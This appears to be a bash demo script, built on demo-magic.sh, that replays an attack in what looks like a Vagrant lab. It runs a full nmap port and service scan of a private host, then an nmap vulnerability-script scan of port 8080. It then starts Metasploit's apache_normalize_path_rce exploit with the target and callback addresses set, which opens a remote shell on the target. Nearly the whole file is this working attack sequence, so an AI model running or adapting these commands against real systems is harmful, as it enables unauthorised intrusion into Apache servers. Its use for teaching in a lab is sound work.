#!/bin/bash

########################
# include the magic
########################
. /vagrant/tools/demo-magic.sh

# hide the evidence
clear

# Commands here

pe "nmap 10.10.78.12 -p- -v -sV"
pe "nmap 10.10.78.12 -p8080 --script=vuln -sV -v"

pe "msfconsole -x \"use exploit/multi/http/apache_normalize_path_rce; set LHOST 10.10.78.10; set SSL false; set RHOSTS 10.10.78.12; set RPORT 8080; run\""